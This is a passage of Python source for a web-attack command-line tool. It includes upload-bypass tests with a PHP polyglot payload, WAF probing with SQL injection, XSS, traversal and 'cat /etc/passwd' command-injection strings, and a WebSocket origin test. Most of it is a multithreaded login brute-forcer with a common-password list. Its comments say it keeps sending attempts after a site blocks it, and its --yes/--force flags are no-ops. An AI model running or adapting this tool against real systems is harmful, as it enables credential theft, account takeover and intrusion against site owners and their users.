            rows.append((label, f"{elapsed:.2f}s", note, ",".join(s.decode() for s in statuses[:3])))
    print(style(f"  baseline {base_time:.2f}s to {host}:{port}", DIM, GREY))
    _report("framing probes", rows, ("probe", "time", "signal", "statuses"))
    if not rows:
        print(style("  no differential — server framing looks consistent", GREEN))
    return 0


# -------------------------------------------------------------- upload ------


def _multipart(field: str, filename: str, content_type: str, body: bytes) -> tuple[bytes, str]:
    boundary = "----szn" + rand_token(12)
    parts = [
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"{field}\"; "
        f"filename=\"{filename}\"\r\nContent-Type: {content_type}\r\n\r\n".encode(),
        body,
        f"\r\n--{boundary}--\r\n".encode(),
    ]
    return b"".join(parts), f"multipart/form-data; boundary={boundary}"


@register("upload", "website", "test upload validation",
          "szn upload <action-url> [--field file]")
def cmd_upload(argv):
    p = _parser("upload", "Try extension, MIME, and polyglot bypasses against an upload action.")
    p.add_argument("url")
    p.add_argument("--field", default="file")
    p.add_argument("--timeout", type=float, default=15.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    payload = b"GIF89a<?php echo 'SZN-OK'; ?>\n"
    rows = []
    for name in UPLOAD_NAMES:
        for ctype in UPLOAD_TYPES:
            body, content_type = _multipart(a.field, name, ctype, payload)
            r = req(url, "POST", body, {"Content-Type": content_type}, timeout=a.timeout)
            accepted = r.status in (200, 201, 202, 204)
            marker = ""
            if accepted:
                match = re.search(r"(https?://[^\s\"'<>]+|/[^\s\"'<>]*\.(?:php|jsp|aspx|svg))",
                                  r.text)
                marker = match.group(1)[:60] if match else "accepted"
            rows.append((name, ctype, str(r.status), marker))
    _report("upload attempts", rows, ("filename", "content-type", "status", "result"))
    accepted = [r for r in rows if r[3]]
    if accepted:
        print(style(f"  {len(accepted)} accepted — an accepted upload is not yet execution; "
                    "fetch the stored file to confirm", YELLOW))
    return 0


# ------------------------------------------------------------------ ws ------


def _ws_frame(payload: bytes, opcode: int = 1, mask: bool = True) -> bytes:
    header = bytearray([0x80 | opcode])
    length = len(payload)
    if length < 126:
        header.append((0x80 if mask else 0) | length)
    elif length < 65536:
        header.append((0x80 if mask else 0) | 126)
        header += struct.pack(">H", length)
    else:
        header.append((0x80 if mask else 0) | 127)
        header += struct.pack(">Q", length)
    if not mask:
        return bytes(header) + payload
    key = os.urandom(4)
    masked = bytes(b ^ key[i % 4] for i, b in enumerate(payload))
    return bytes(header) + key + masked


@register("ws", "website", "assess WebSocket handshake and framing",
          "szn ws <ws-url> [--origin http://evil.test]")
def cmd_ws(argv):
    p = _parser("ws", "Handshake, origin policy, frame masking, and close behaviour.")
    p.add_argument("url")
    p.add_argument("--origin", default="http://evil.test")
    p.add_argument("--message", default="szn-probe")
    p.add_argument("--timeout", type=float, default=8.0)
    a = p.parse_args(argv)
    raw = a.url.replace("wss://", "https://").replace("ws://", "http://")
    parts = urllib.parse.urlsplit(norm_url(raw))
    host, port, tls = hostport(parts.scheme + "://" + parts.netloc)
    path = parts.path or "/"
    if parts.query:
        path += "?" + parts.query
    key = base64.b64encode(os.urandom(16)).decode()
    handshake = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUpgrade: websocket\r\n"
                 f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\n"
                 f"Sec-WebSocket-Version: 13\r\nOrigin: {a.origin}\r\n"
                 f"User-Agent: szn\r\n\r\n").encode()
    data = raw_http(host, port, handshake, a.timeout, tls)
    head = data.split(b"\r\n\r\n", 1)[0].decode("latin-1")
    status = re.search(r"HTTP/1\.1 (\d{3})", head)
    accept = re.search(r"(?i)sec-websocket-accept:\s*(\S+)", head)
    expected = base64.b64encode(hashlib.sha1(
        (key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode()).digest()).decode()
    print(style(f"  handshake {status.group(1) if status else '?'}  origin={a.origin}", PURPLE))
    print(style(f"  accept    {'valid' if accept and accept.group(1) == expected else 'missing/invalid'}",
                DIM, GREY))

    rows = []
    sock = socket.create_connection((host, port), a.timeout)
    try:
        if tls:
            sock = ssl.create_default_context().wrap_socket(sock, server_hostname=host)
        sock.sendall(handshake)
        sock.settimeout(3)
        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = sock.recv(4096)
            if not chunk:
                break
            buf += chunk
        sock.sendall(_ws_frame(a.message.encode(), 1, mask=True))
        reply = sock.recv(4096)
        rows.append(("masked text", "sent", "reply %d B" % len(reply)))
        sock.sendall(_ws_frame(b"", 8, mask=True))
        rows.append(("close", "sent", "opcode 8"))
    except Exception as exc:
        rows.append(("frame", "error", str(exc)[:40]))
    finally:
        try:
            sock.close()
        except Exception:
            pass
    _report("frame exchange", rows, ("test", "state", "detail"))
    return 0


# ----------------------------------------------------------------- waf ------


WAF_SIGNS = (
    ("Cloudflare", ("cf-ray", "server: cloudflare", "__cf_bm", "cf-chl")),
    ("Akamai", ("akamai", "x-akamai", "ak_bmsc")),
    ("Imperva", ("incapsula", "visid_incap", "x-iinfo")),
    ("F5 BIG-IP", ("bigip", "tscookie", "x-wa-info")),
    ("AWS WAF", ("awselb", "x-amzn-requestid", "aws-waf-token")),
    ("Sucuri", ("x-sucuri-id", "sucuri")),
    ("ModSecurity", ("mod_security", "modsecurity", "nyob")),
    ("Fastly", ("x-fastly", "fastly-io")),
    ("Varnish", ("x-varnish", "via: 1.1 varnish")),
)


@register("waf", "website", "evaluate defensive behaviour and fingerprint the WAF",
          "szn waf <url>")
def cmd_waf(argv):
    p = _parser("waf", "Fingerprint the edge, then measure which payload classes get blocked.")
    p.add_argument("url")
    p.add_argument("--timeout", type=float, default=10.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    base = req(url, timeout=a.timeout)
    blob = ("\n".join(f"{k}: {v}" for k, v in base.headers.items()) + "\n"
            + base.header("set-cookie") + "\n" + base.text[:4000]).lower()
    detected = [name for name, signs in WAF_SIGNS if any(s in blob for s in signs)]
    print(style(f"  edge     {', '.join(detected) if detected else 'no signature matched'}", PURPLE))
    print(style(f"  server   {base.header('server', '-')}   status {base.status}", DIM, GREY))

    probes = (
        ("sqli", "?id=1' OR '1'='1"),
        ("xss", "?q=<script>alert(1)</script>"),
        ("traversal", "?file=../../../../etc/passwd"),
        ("cmdi", "?cmd=;cat /etc/passwd"),
        ("scanner-ua", None),
    )
    rows = []
    for label, query in probes:
        if query is None:
            r = req(url, headers={"User-Agent": "sqlmap/1.8.7#stable"}, timeout=a.timeout)
        else:
            key, _, value = query.lstrip("?").partition("=")
            joiner = "&" if "?" in url else "?"
            r = req(f"{url}{joiner}{key}={urllib.parse.quote(value, safe='')}",
                    timeout=a.timeout)
        if r.error:
            rows.append((label, "ERR", "-", "error"))
            continue
        if r.status in (403, 406, 419, 429, 501, 503):
            verdict = "blocked"
        elif not _same_shape(base, r, 0.05):
            verdict = "different"
        else:
            verdict = "passed"
        rows.append((label, str(r.status), f"{r.size()} B", verdict))
    _report("payload classes", rows, ("class", "status", "size", "verdict"))
    blocked = sum(1 for r in rows if r[3] in ("blocked", "different"))
    errors = sum(1 for r in rows if r[3] == "error")
    print(style(f"  {blocked}/{len(rows)} classes changed the response"
                + (f" · {errors} could not be sent" if errors else ""), DIM, GREY))
    return 0


# ------------------------------------------------------------ ratelimit -----


@register("ratelimit", "website", "evaluate request throttling",
          "szn ratelimit <url> [-n 40] [-w 0.05]")
def cmd_ratelimit(argv):
    p = _parser("ratelimit", "Burst until the server answers 429/503, and read Retry-After.")
    p.add_argument("url")
    p.add_argument("-n", "--count", "--requests", dest="count", type=int, default=40)
    p.add_argument("-w", "--wait", type=float, default=0.05)
    p.add_argument("--timeout", type=float, default=8.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    rows = []
    first_limit = None
    for i in range(1, a.count + 1):
        r = req(url, timeout=a.timeout, follow=False)
        if r.status in (429, 503) and first_limit is None:
            first_limit = i
        if i <= 5 or r.status in (429, 503) or i == a.count:
            rows.append((str(i), str(r.status), r.header("retry-after", "-") or "-",
                         f"{r.elapsed * 1000:.0f} ms"))
        if a.wait:
            time.sleep(a.wait)
    _report("burst", rows, ("req", "status", "retry-after", "time"))
    if first_limit:
        print(style(f"  throttled at request {first_limit}", YELLOW))
    else:
        print(style(f"  no throttle in {a.count} requests at {a.wait}s spacing", GREEN))
    return 0


# ---------------------------------------------------- password testing -----

# The values people actually pick, first. Small on purpose: this is the
# handful worth trying before a longer list.
COMMON_PASSWORDS = (
    "123456", "password", "123456789", "12345678", "12345", "qwerty", "1234567",
    "111111", "123123", "abc123", "1234567890", "1234", "password1", "000000",
    "qwerty123", "1q2w3e", "aa12345678", "iloveyou", "dragon", "monkey",
    "letmein", "welcome", "admin", "admin123", "root", "toor", "pass", "test",
    "guest", "changeme", "secret", "master", "sunshine", "princess", "football",
    "baseball", "shadow", "superman", "batman", "trustno1", "hello", "hello123",
    "freedom", "whatever", "qazwsx", "1qaz2wsx", "zaq12wsx", "asdfgh", "zxcvbn",
    "qwertyuiop", "1q2w3e4r", "1q2w3e4r5t", "password123", "p@ssw0rd", "P@ssw0rd",
    "P@ssw0rd!", "Summer2024!", "Winter2024!", "Spring2024!", "Autumn2024!",
    "January2024!", "Company123", "Welcome1", "Welcome123", "Passw0rd",
)


def _url_path(url: str) -> str:
    """Just the path and query, which is what the browser client takes."""
    parts = urllib.parse.urlsplit(url)
    return (parts.path or "/") + (("?" + parts.query) if parts.query else "")


class LoginPage:
    """The login page the operator typed, and the form fields it carries.

    The rule this tool enforces is the one that makes a result trustworthy:
    the page has to hold exactly one password field. Two password fields means
    a sign-up form or a change-password form, and testing either of those tells
    you nothing about a login. Everything else - the username field, hidden
    tokens, the method - is read off that one form.
    """

    def __init__(self, url: str, timeout: float = 8.0,
                 user_field: str = "", pass_field: str = "",
                 source: "LoginPage | None" = None) -> None:
        self.url = norm_url(url)
        self.timeout = timeout
        self.user_override = user_field
        self.pass_override = pass_field
        self.browser = _browser()(self.url, timeout=timeout, insecure=True)
        self.path = _url_path(self.url)
        self.method = "post"
        self.hidden: dict[str, str] = {}
        self.user_field = ""
        self.pass_field = "password"
        self.error = ""
        self.wall = ""
        self.ready = self._adopt(source) if source is not None else self.refresh()

    def _adopt(self, other: "LoginPage") -> bool:
        """Copy a page that was already read, instead of fetching it again.

        Every worker used to pay one GET just to learn fields the first read
        already had. Only a token-bearing form needs its own read, because each
        worker keeps its own cookie jar.
        """
        self.method = other.method
        self.hidden = dict(other.hidden)
        self.user_field = other.user_field
        self.pass_field = other.pass_field
        self.error = other.error
        self.wall = other.wall
        return other.ready

    def refresh(self) -> bool:
        r = self.browser.get(self.path)
        if r.get("status", 0) == 0:
            self.error = r.get("error") or "no response from that page"
            return False
        # A wall answers before the box does. Say which wall, not "no password
        # field" - a 404 or a cloudflare 200 means the address is wrong or the
        # page is refusing, and neither is a login page missing its box.
        wall = _blocked(r)
        if wall:
            self.wall = wall
            self.error = wall
            return False
        text = r.get("text") or ""
        scan = FormScan()
        try:
            scan.feed(text)
        except Exception:
            pass

        password_inputs = [i for i in scan.inputs if i["type"] == "password"]
        if not password_inputs:
            self.error = ("that page has no password field - point this at the page "
                          "that holds the login box")
            return False
        if len(password_inputs) > 1:
            self.error = (f"that page has {len(password_inputs)} password fields - "
                          f"this works on a page with exactly one (a sign-in box, "
                          f"not a sign-up or change-password form)")
            return False

        field = password_inputs[0]
        form = next((f for f in scan.forms if field in f["inputs"]), None)
        self.method = (form["method"] if form and form["method"] in ("get", "post")
                       else "post")
        self.pass_field = self.pass_override or field["name"] or "password"
        self.user_field = self.user_override or next(
            (i["name"] for i in (form["inputs"] if form else scan.inputs)
             if i["name"] != field["name"]
             and any(k in i["name"].lower() for k in LOGIN_FIELDS)), "")

        self.hidden = {}
        for item in (form["inputs"] if form else scan.inputs):
            name = item["name"]
            if not name or name in (self.user_field, self.pass_field):
                continue
            if item["type"] in ("submit", "button", "reset", "image", "file"):
                continue
            if item["type"] in ("checkbox", "radio") and not item["value"]:
                continue
            self.hidden[name] = item["value"]
        return True

    def submit(self, user: str, password: str) -> dict:
        """One attempt, sent straight at the url the operator typed."""
        data = dict(self.hidden)
        if self.user_field:
            data[self.user_field] = user
        data[self.pass_field] = password
        return _submit(self.browser, self.path, self.url, self.method, data)


def _submit(browser, path: str, url: str, method: str, data: dict) -> dict:
    """Form-encode and send. Shared by the parsed form and the direct route."""
    body = urllib.parse.urlencode(data)
    origin = urllib.parse.urlsplit(url)
    extra = {
        "content-type": "application/x-www-form-urlencoded",
        "referer": url,
        "origin": f"{origin.scheme}://{origin.netloc}",
    }
    if method == "post":
        return browser.get(path, method="POST", body=body.encode(), extra=extra)
    sep = "&" if "?" in path else "?"
    return browser.get(path + sep + body, extra=extra)


class DirectPage:
    """No page parse. The value goes straight at the url as a form post.

    This is the route for an endpoint with no form to read - an api login, a box
    drawn by script, or a page whose token handling would swallow every attempt.
    Nothing is carried: no hidden fields, no cookie from a page load, only the
    field names the operator gave. The exactly-one-password-field rule does not
    apply here, because nothing is read.
    """

    def __init__(self, url: str, timeout: float = 8.0,
                 user_field: str = "", pass_field: str = "") -> None:
        self.url = norm_url(url)
        self.timeout = timeout
        self.browser = _browser()(self.url, timeout=timeout, insecure=True)
        self.path = _url_path(self.url)
        self.method = "post"
        self.hidden: dict[str, str] = {}
        self.user_field = user_field
        self.pass_field = pass_field or "password"
        self.error = ""
        self.ready = True

    def refresh(self) -> bool:
        return True

    def submit(self, user: str, password: str) -> dict:
        data = {}
        if self.user_field:
            data[self.user_field] = user
        data[self.pass_field] = password
        # Always POST. The page's own method is never read on this route, so a
        # form that says GET cannot turn the attempt into a query string.
        return _submit(self.browser, self.path, self.url, "post", data)


def _shape(r: dict) -> dict:
    text = r.get("text") or ""
    # text_l is the same string lowercased once. _judge runs per attempt and
    # used to re-lower the whole baseline page every time.
    return {"status": r.get("status", 0),
            "location": r.get("headers", {}).get("location", ""),
            "size": len(r.get("body", b"")),
            "text": text,
            "text_l": text.lower()}


def _lands_on(location: str, want: str, page: str) -> bool:
    """Does this Location land where the operator said a login lands?

    `want` may be a full address, a bare path (/dashboard), or just a word
    (dashboard). A deeper path under the wanted one still counts: /dashboard/home
    is the dashboard.
    """
    got = urllib.parse.urljoin(page, location)
    g = urllib.parse.urlsplit(got)
    w = urllib.parse.urlsplit(want)
    if w.scheme and w.netloc:
        if (w.scheme, w.netloc.lower()) != (g.scheme, g.netloc.lower()):
            return False
    gp = g.path.rstrip("/") or "/"
    wp = w.path.rstrip("/")
    if not wp:
        return True
    if not wp.startswith("/"):
        return gp.lstrip("/").startswith(wp) or wp in gp
    return gp == wp or gp.startswith(wp + "/")


def _judge(base: dict, r: dict, success_text: str, fail_text: str,
           redirect_to: str = "", page: str = "") -> tuple[bool, str]:
    """Did this response differ from the known-wrong baseline, and how?

    One differing signal is not proof, so the reason comes back with the
    verdict and is printed next to the row. Anything 4xx/5xx is a refusal no
    matter what the body says - a token-expired page that happens to lack the
    word "invalid" is not a login.

    When the operator names the page a login lands on, that redirect is the
    only thing that counts: every signal below is a guess by comparison.
    """
    status = r.get("status", 0)
    if status == 0:
        return False, "no response"
    text = (r.get("text") or "").lower()
    if success_text and success_text.lower() in text:
        return True, "success text found"
    location = r.get("headers", {}).get("location", "")
    if redirect_to:
        if status >= 400 or not location:
            return False, ""
        if redirect_to.strip() in ("any", "*"):
            return True, f"redirected to {location}"
        if _lands_on(location, redirect_to, page):
            return True, f"redirected to {location}"
        return False, ""
    if status >= 400:
        return False, ""

    if status != base["status"] and status in (200, 201, 202, 204,
                                               301, 302, 303, 307, 308):
        return True, f"status {base['status']} -> {status}"

    if location and location != base["location"]:
        return True, "redirect target changed"

    if fail_text:
        marker = fail_text.lower()
        if marker in base["text_l"] and marker not in text:
            return True, "failure text gone"

    size = len(r.get("body", b""))
    if base["size"] and abs(size - base["size"]) / max(base["size"], size) > 0.25:
        return True, f"page shape changed ({base['size']} -> {size} B)"
    return False, ""


BLOCK_MARKS = (
    "attention required", "just a moment", "checking your browser",
    "cf-error-details", "cloudflare ray id", "web application firewall",
    "request blocked", "you have been blocked", "access denied",
    "direct ip access not allowed", "sorry, you have been blocked",
)
# Cloudflare numbers its refusals in the body: "error code: 1003", "Error 1020".
BLOCK_CODE = re.compile(r"error(?:\s+code)?:?\s*\d{3,4}\b")


def _blocked(r: dict) -> str:
    """Is this an answer, or a refusal to answer? Returns the plain reason.

    A 200 is not proof of a login page: Cloudflare and most WAFs serve their
    block page with a 200. The marks below are the bodies those pages carry, so
    a run stops at the first one instead of grinding a thousand values into a
    wall.
    """
    status = r.get("status", 0)
    if status == 0:
        return "no response from that address"
    text = (r.get("text") or "").lower()
    for mark in BLOCK_MARKS:
        if mark in text:
            return f"the page answered with a block page ({mark})"
    code = BLOCK_CODE.search(text)
    if code:
        return f"the page answered with a block page ({code.group(0)})"
    if status == 403:
        return "the server refused the request (403)"
    if status == 404:
        return "nothing is at that address (404)"
    if status == 429:
        return ("the site is throttling requests (429) - wait, then try a "
                "lower --workers")
    if 500 <= status <= 599:
        return f"the server is failing (status {status})"
    return ""


def _next_step(why: str, mode: str) -> str:
    """What to try after a wall, in plain words, matched to what the wall was."""
    if "throttling" in why:
        return "wait a minute, then run it again with a lower --workers"
    if "server is failing" in why:
        return "the site is failing right now - try again later"
    if "no response" in why:
        return "nothing answered - check the address and the port"
    if "block page" in why:
        return ("the page is refusing automated requests - try send as direct, "
                "or check the address" if mode == "form"
                else "the page is refusing automated requests - check the address")
    return ("try send as direct, or check the address" if mode == "form"
            else "check the address - the target refused the request")


def _attempt_worker(page: str, timeout: float, user: str, success_text: str,
                    fail_text: str, delay: float, values, lock, counter: list,
                    stop: threading.Event, results: list, bases: list,
                    warnings: list, refresh_every: int = 25,
                    user_field: str = "", pass_field: str = "",
                    mode: str = "form", probe: dict | None = None,
                    shared: object = None, redirect_to: str = "") -> None:
    if mode == "direct":
        form = DirectPage(page, timeout, user_field, pass_field)
    else:
        # shared carries the fields a page read already produced, so a worker
        # does not spend a GET re-learning them.
        form = LoginPage(page, timeout, user_field, pass_field, source=shared)
    if not form.ready:
        with lock:
            results.append((0, "", 0, 0, "", "form error", form.error))
        return
    # The pre-flight probe already asked what a wrong password looks like, so
    # it is the baseline. Sending a second one only doubles the noise a wall
    # counts against the address.
    base_r = probe if probe is not None else \
        form.submit(user, "szn-wrong-" + rand_token(10))
    base = _shape(base_r)
    with lock:
        bases.append(base)
    if success_text and success_text.lower() in base["text"].lower():
        # the marker is already on the failure page - trusting it would call
        # every wrong password a hit
        with lock:
            if not warnings:
                warnings.append(f"success text {success_text!r} is already on the "
                                f"failure page - ignored")
        success_text = ""

    tries = 0
    blocks = 0
    while not stop.is_set():
        with lock:
            try:
                value = next(values)
            except StopIteration:
                return
            counter[0] += 1
            idx = counter[0]
        r = form.submit(user, value)
        tries += 1
        # A token that expired or a server that throttled is not a wrong
        # password: refresh the page and resend the same value before it
        # counts as an attempt. Nothing to refresh on the direct route.
        for _retry in range(2 if mode != "direct" else 0):
            status = r.get("status", 0)
            if status in (419, 440):
                form.refresh()
                time.sleep(max(delay, 0.3))
            elif status == 429:
                form.refresh()
                time.sleep(max(delay, 1.0))
            else:
                break
            r = form.submit(user, value)
        blocked = _blocked(r)
        if blocked:
            location = r.get("headers", {}).get("location", "")
            with lock:
                results.append((idx, value, r.get("status", 0),
                                len(r.get("body", b"")), location, "blocked", blocked))
                if not warnings:
                    warnings.append(f"the target started refusing attempts - "
                                    f"first at attempt {idx} ({blocked})")
            # A refusal is reported, not obeyed: the run still sends the number
            # of values it was told to send. The first refusal backs off
            # properly; after that the pause is short, so a walled target cannot
            # turn a five-thousand-value run into an hour of waiting.
            blocks += 1
            time.sleep(max(delay, 0.5 if blocks == 1 else 0.05))
            continue
        hit, why = _judge(base, r, success_text, fail_text, redirect_to, page)
        location = r.get("headers", {}).get("location", "")
        with lock:
            results.append((idx, value, r.get("status", 0), len(r.get("body", b"")),
                            location, "accepted" if hit else "", why))
        # An accepted value is reported and the run carries on: the count is the
        # contract, and a site can answer two values the same way.
        if r.get("status", 0) in (403, 419, 429, 503):
            # Only a token-bearing form is worth re-reading here; on a plain
            # form this was a wasted GET in the middle of the run.
            if _tokenised(form):
                form.refresh()
            time.sleep(max(delay, 0.8))
            continue
        if refresh_every and tries % refresh_every == 0:
            form.refresh()
        if delay:
            time.sleep(delay)


# A hidden field whose name holds one of these goes stale, so the page has to
# be read again mid-run. A plain form never does.
TOKEN_HINTS = ("csrf", "token", "nonce", "authenticity", "_wpnonce", "sessid")


def _tokenised(form) -> bool:
    """Does this form carry a token that expires between attempts?"""
    return any(any(hint in name.lower() for hint in TOKEN_HINTS)
               for name in getattr(form, "hidden", ()))


# ------------------------------------------- what has already been tried ----


def _seen_path(page: str, length: int) -> str:
    """One file per target and digit count, so a re-run never repeats a number.

    The port is part of the key: two services on one host are two targets, and
    a number spent against one says nothing about the other.
    """
    parts = urllib.parse.urlsplit(page)
    host = (parts.hostname or "target").replace(":", "_")
    port = parts.port or (443 if parts.scheme == "https" else 80)
    return os.path.join(ensure_state("seen"), f"{host}-{port}-{length}digit.txt")


def _load_seen(path: str) -> set[str]:
    try:
        with open(path, encoding="utf-8") as fh:
            return {line.strip() for line in fh if line.strip()}
    except OSError:
        return set()


def _remember(path: str, values, reset: bool = False) -> None:
    """Record what was actually sent.

    Only attempted values are written: a run that stops early has drawn numbers
    it never sent, and burning those would cost the next run real attempts.
    `reset` truncates first, for a run that starts the space over.
    """
    values = [value for value in values if value]
    if not values and not reset:
        return
    try:
        os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
        with open(path, "w" if reset else "a", encoding="utf-8", newline="\n") as fh:
            for value in values:
                fh.write(value + "\n")
    except OSError:
        pass


def _fresh_number(space: int, length: int, used: set) -> str:
    """A number that is not in `used`, drawn at random.

    Random first, then walk forward from the draw until a free slot turns up.
    A plain retry loop crawls once most of a short space is taken - length 1
    with nine of ten numbers already used would spin for a long time.
    """
    n = secrets.randbelow(space)
    for _ in range(space):
        value = str(n).zfill(length)
        if value not in used:
            return value
        n += 1
        if n >= space:
            n = 0
    return ""


def _write_lines(path: str, rows) -> None:
    """One `[value] accepted` line per attempt - readable in any editor."""
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as fh:
        for value, verdict in rows:
            fh.write(f"[{value}] {verdict}\n")


def _run_attempts(page: str, a, values, label: str, remember=None,
                  note: str = "") -> int:
    """Shared body of both tools: build the request, run the values, report."""
    mode = getattr(a, "mode", "form")
    maker = DirectPage if mode == "direct" else LoginPage
    form = maker(page, a.timeout, a.user_field, a.pass_field)
    if not form.ready:
        log("err", form.error)
        if getattr(form, "wall", ""):
            print(style(f"  what next  {_next_step(form.wall, mode)}", DIM, GREY))
        return 1

    how = "direct" if mode == "direct" else "form"
    print(style(f"  target   {page}", PURPLE))
    print(style(f"  sends to {page}  ({form.method.upper()}, {how})", PURPLE))
    fields = form.pass_field if not form.user_field else \
        f"{form.user_field} + {form.pass_field}"
    carried = f"   ({len(form.hidden)} hidden field(s) carried)" if form.hidden else ""
    print(style(f"  fields   {fields}{carried}", DIM, GREY))
    want_redirect = getattr(a, "redirect", "").strip()
    if want_redirect:
        where = "anywhere" if want_redirect in ("any", "*") else want_redirect
        print(style(f"  checks   a login has to land on {where} - nothing else "
                    f"counts", PURPLE))
    if mode == "direct" and a.user and not form.user_field:
        print(style("  note     no user field given - sending the password only "
                    "(set user field to send one)", YELLOW))
    if note:
        print(style(f"  note     {note}", DIM, GREY))

    # One probe before any value is spent, so the baseline is known.
    probe = form.submit(a.user, "szn-wrong-" + rand_token(10))
    wall = _blocked(probe)
    if wall:
        # The very first request was refused. Nothing has been spent yet and the
        # count is still owed, so the run goes ahead with the refusal as its
        # baseline: every attempt is judged against a page that already says no.
        print(style(f"  note     the first request was refused ({wall}) - sending "
                    f"every value anyway", YELLOW))

    workers = max(1, min(64, int(getattr(a, "workers", 1) or 1)))
    # Re-reading the page mid-run costs one whole GET and buys nothing on a form
    # with no expiring token - the 419/440/429 branch already refreshes when the
    # server says the session went stale.
    every = 25 if _tokenised(form) else 0
    lock = threading.Lock()
    counter = [0]
    stop = threading.Event()
    results: list[tuple] = []
    bases: list[dict] = []
    warnings: list[str] = []

    print(style(f"  trying   {label} as {a.user!r}  -  {workers} at a time", DIM, GREY))
    started = time.time()
    threads = []
    for _ in range(workers):
        t = threading.Thread(
            target=_attempt_worker,
            args=(page, a.timeout, a.user, a.success_text, a.fail_text, a.delay,
                  values, lock, counter, stop, results, bases, warnings,
                  every, a.user_field, a.pass_field, mode, probe,
                  None if every else form, getattr(a, "redirect", "")),
            daemon=True)
        t.start()
        threads.append(t)
    try:
        for t in threads:
            t.join()
    except KeyboardInterrupt:
        stop.set()
        for t in threads:
            t.join(timeout=2.0)

    for note in warnings:
        print(style(f"  note     {note}", YELLOW))

    elapsed = time.time() - started
    results.sort(key=lambda row: row[0])
    errors = [row for row in results if row[5] == "form error"]
    if errors:
        log("err", errors[0][6])
        return 1

    if bases:
        base = bases[0]
        where = f" -> {base['location']}" if base["location"] else ""
        print(style(f"  baseline {base['status']}  -  {base['size']} B{where}"
                    f"   (one deliberately wrong password)", DIM, GREY))

    accepted = [row for row in results if row[5] == "accepted"]
    walled = [row for row in results if row[5] == "blocked"]
    tried = len(results)

    # Only what was accepted is listed. A rejected attempt proves nothing the
    # summary does not, and 200 of them buried the row that mattered. Every
    # attempt still lands in the saved file, in order.
    for idx, value, _status, _size, _loc, _verdict, why in accepted:
        print(style(f"  accepted  {value!r}  on attempt {idx}  ({why})", GREEN))
    if accepted:
        if len(accepted) > 1:
            print(style(f"  found     {len(accepted)} accepted value(s) in {tried} "
                        f"attempt(s)", GREEN))
    else:
        print(style(f"  no accepted value in {tried} attempt(s)", YELLOW))
        if not walled:
            print(style("  what next  try --success-text with a word only the "
                        "logged-in page shows", DIM, GREY))
    if walled and not accepted:
        print(style(f"  what next  {_next_step(walled[0][6], mode)}", DIM, GREY))

    rate = tried / elapsed if elapsed > 0 else 0.0
    print(style(f"  tried     {tried} value(s) in {elapsed:.1f}s  -  {rate:,.0f}/s",
                DIM, GREY))

    # What was sent, in the order it was sent, one line each. format:
    #   [123456] rejected
    #   [654321] accepted
    rows = [(value, "accepted" if verdict == "accepted" else "rejected")
            for _idx, value, _st, _sz, _loc, verdict, _why in results]
    out = a.output or os.path.join(
        ensure_state("jobs"),
        f"{label.split()[0]}-{urllib.parse.urlsplit(page).hostname or 'target'}"
        f"-{now_stamp()}.txt")
    payload = {
        "target": page,
        "method": form.method,
        "user_field": form.user_field,
        "pass_field": form.pass_field,
        "user": a.user,
        "mode": label,
        "sent_as": mode,
        "started": now_stamp(),
        "seconds": round(elapsed, 2),
        "attempts": len(results),
        "accepted": [{"value": value, "attempt": idx, "why": why}
                     for idx, value, _st, _sz, _loc, _ver, why in accepted],
        "results": [{"attempt": idx, "password": value, "status": status,
                     "size": size, "redirect": location, "verdict": verdict,
                     "why": why} for idx, value, status, size, location, verdict, why in results],
    }
    if remember is not None:
        remember([row[1] for row in results])
    try:
        if out.lower().endswith(".json"):
            write_json(out, payload)
        else:
            _write_lines(out, rows)
        print(style(f"  saved    {out}", DIM, GREY))
    except OSError as exc:
        print(style(f"  could not save the report: {exc}", YELLOW))
    return 1 if (walled and not accepted) else 0


def _common_args(p, extra: str) -> None:
    """The settings both password tools share, each with a plain-word help."""
    p.add_argument("url", help="the full address of the page with the login box")
    p.add_argument("--user", default="admin",
                   help="the account to try; skipped when there is no user field to send it in")
    p.add_argument("--user-field", default="",
                   help="the field name the account goes in; form reads it off the page, "
                        "direct sends no account unless you name one")
    p.add_argument("--pass-field", default="", help="override the password field name")
    p.add_argument("--success-text", default="",
                   help="a word that only appears once logged in, e.g. 'logout'")
    p.add_argument("--redirect", default="",
                   help="the address a successful login lands on, e.g. /dashboard or "
                        "https://site.com/home; 'any' accepts any redirect at all; "
                        "blank means do not check")
    p.add_argument("--fail-text", default="invalid",
                   help="the word a rejected attempt shows (default: invalid)")
    p.add_argument("--delay", type=float, default=0.0,
                   help="seconds to wait between attempts")
    p.add_argument("--workers", type=int, default=8,
                   help="how many attempts run at the same time (default 8; "
                        "lower it to 1 if the site starts throttling)")
    p.add_argument("--timeout", type=float, default=8.0, help="seconds per request")
    p.add_argument("--output", default="",
                   help="where to save the report; a path ending in .json saves json, "
                        "anything else saves one '[value] accepted' line per attempt")
    p.add_argument("--yes", action="store_true", help="accepted for compatibility")
    p.add_argument("--force", action="store_true", help="accepted for compatibility")
    if extra:
        p.epilog = extra


@register("passlist", "website",
          "try a list of passwords against one login page",
          "szn passlist <url> [--list file] [--count 50] [--user admin] [--workers 8] "
          "[--redirect /dashboard] [--output file]",
          aliases=("password-BF", "passbf", "pbf"),
          params=(
              Param("login page", "", "text",
                    "the full address, e.g. https://site.com/login"),
              Param("user name", "--user", "text",
                    "the account to try; a page with no user field ignores it", "admin"),
              Param("wordlist", "--list", "text",
                    "a text file, one password per line; blank uses the built-in list"),
              Param("how many", "--count", "int",
                    "how many entries from the list to try; 0 means the whole list", 50),
              Param("redirect to", "--redirect", "text",
                    "the address a successful login lands on, e.g. /dashboard; "
                    "'any' accepts any redirect; blank means do not check"),
              Param("wait between", "--delay", "float",
                    "seconds between attempts; raise it if the site throttles", 0.0),
              Param("at a time", "--workers", "int",
                    "how many attempts run at once; 8 is the default, 1 is one "
                    "at a time", 8),
              Param("save to", "--output", "text",
                    "where the report goes; a .json path saves json, anything "
                    "else saves one '[value] accepted' line per attempt"),
          ))
def cmd_passlist(argv):
    p = _parser("passlist",
                "Send each password from a list at one login page and report which "
                "one is accepted. The page must hold exactly one password field.")
